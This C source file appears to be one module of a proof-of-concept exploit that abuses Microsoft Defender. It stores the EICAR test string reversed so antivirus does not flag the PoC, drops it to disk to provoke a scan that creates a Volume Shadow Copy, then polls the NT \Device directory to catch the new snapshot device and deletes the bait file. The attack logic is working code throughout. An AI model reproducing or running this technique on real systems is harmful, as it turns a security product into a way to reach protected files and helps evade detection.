#include "vss.h"

// ---------------------------------------------------------------------------
// EICAR test string — stored reversed to avoid AV flagging the PoC itself
// ---------------------------------------------------------------------------

static const char EICAR_REVERSED[] = "*H+H$!MOC.EIEI$}7)CC7)^P(5XZP\\4[PAP@%P!O5X";

static void BuildEicar(char* pOut)
{
    int len = (int)strlen(EICAR_REVERSED);
    for (int i = 0; i < len; i++) {
        pOut[i] = EICAR_REVERSED[len - 1 - i];
    }
    pOut[len] = '\0';
}

// ---------------------------------------------------------------------------
// Drop EICAR file to trigger Defender scan → VSS creation
// ---------------------------------------------------------------------------

BOOL DropEicar(const WCHAR* wszPath)
{
    char szEicar[128];
    BuildEicar(szEicar);

    HANDLE hFile = CreateFileW(
        wszPath,
        GENERIC_WRITE,
        0,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to create EICAR file: %u", GetLastError());
        return FALSE;
    }

    DWORD cbWritten;
    WriteFile(hFile, szEicar, (DWORD)strlen(szEicar), &cbWritten, NULL);
    CloseHandle(hFile);

    LOG_OK("EICAR test file dropped: %S", wszPath);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Enumerate existing VSS snapshot devices in \Device\
// ---------------------------------------------------------------------------

DWORD EnumerateExistingVSS(WCHAR(*pEntries)[MAX_PATH], DWORD dwMaxEntries)
{
    DWORD dwCount = 0;
    HANDLE hDir = NULL;
    NTSTATUS status;
    UNICODE_STRING usDir;
    OBJECT_ATTRIBUTES oa;

    InitObjAttr(&oa, &usDir, DEVICE_DIR);
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    status = g_Nt.NtOpenDirectoryObject(&hDir, DIRECTORY_QUERY | DIRECTORY_TRAVERSE, &oa);
    if (!NT_SUCCESS(status)) {
        LOG_ERR("NtOpenDirectoryObject(\\Device) failed: 0x%08X", status);
        return 0;
    }

    BYTE buffer[4096];
    ULONG ctx = 0;
    ULONG retLen = 0;
    BOOLEAN restart = TRUE;

    while (TRUE) {
        status = g_Nt.NtQueryDirectoryObject(
            hDir, buffer, sizeof(buffer), FALSE, restart, &ctx, &retLen
        );
        restart = FALSE;

        if (!NT_SUCCESS(status) && status != STATUS_MORE_ENTRIES)
            break;

        POBJECT_DIRECTORY_INFORMATION pInfo = (POBJECT_DIRECTORY_INFORMATION)buffer;
        while (pInfo->Name.Length > 0) {
            // Check if name starts with "HarddiskVolumeShadowCopy"
            if (pInfo->Name.Length >= sizeof(VSS_PREFIX) - sizeof(WCHAR)) {
                if (_wcsnicmp(pInfo->Name.Buffer, VSS_PREFIX,
                    (sizeof(VSS_PREFIX) / sizeof(WCHAR)) - 1) == 0)
                {
                    if (dwCount < dwMaxEntries) {
                        wsprintfW(pEntries[dwCount], L"\\Device\\%.*s",
                            pInfo->Name.Length / sizeof(WCHAR),
                            pInfo->Name.Buffer);
                        dwCount++;
                    }
                }
            }
            pInfo++;
        }

        if (status != STATUS_MORE_ENTRIES)
            break;
    }

    g_Nt.NtClose(hDir);
    return dwCount;
}

// ---------------------------------------------------------------------------
// Monitor for new VSS snapshots
// ---------------------------------------------------------------------------

BOOL MonitorVSSCreation(WCHAR* wszDevicePath, DWORD dwTimeoutMs)
{
    // Snapshot existing VSS entries
    WCHAR existingVSS[32][MAX_PATH];
    DWORD dwExisting = EnumerateExistingVSS(existingVSS, 32);

    LOG_INFO("Found %u existing VSS snapshots, monitoring for new...", dwExisting);

    DWORD dwStart = GetTickCount();

    while (TRUE) {
        DWORD dwElapsed = GetTickCount() - dwStart;
        if (dwElapsed >= dwTimeoutMs) {
            LOG_ERR("VSS monitoring timed out after %u ms", dwTimeoutMs);
            return FALSE;
        }

        WCHAR currentVSS[32][MAX_PATH];
        DWORD dwCurrent = EnumerateExistingVSS(currentVSS, 32);

        // Find any entry in current that wasn't in existing
        for (DWORD i = 0; i < dwCurrent; i++) {
            BOOL bFound = FALSE;
            for (DWORD j = 0; j < dwExisting; j++) {
                if (wcscmp(currentVSS[i], existingVSS[j]) == 0) {
                    bFound = TRUE;
                    break;
                }
            }
            if (!bFound) {
                wcscpy_s(wszDevicePath, MAX_PATH, currentVSS[i]);
                LOG_OK("New VSS snapshot detected: %S", wszDevicePath);
                return TRUE;
            }
        }

        Sleep(500);  // Poll every 500ms
    }
}

// ---------------------------------------------------------------------------
// Cleanup
// ---------------------------------------------------------------------------

void CleanupEicar(const WCHAR* wszPath)
{
    DeleteFileW(wszPath);
    LOG_INFO("Cleaned up EICAR file");
}
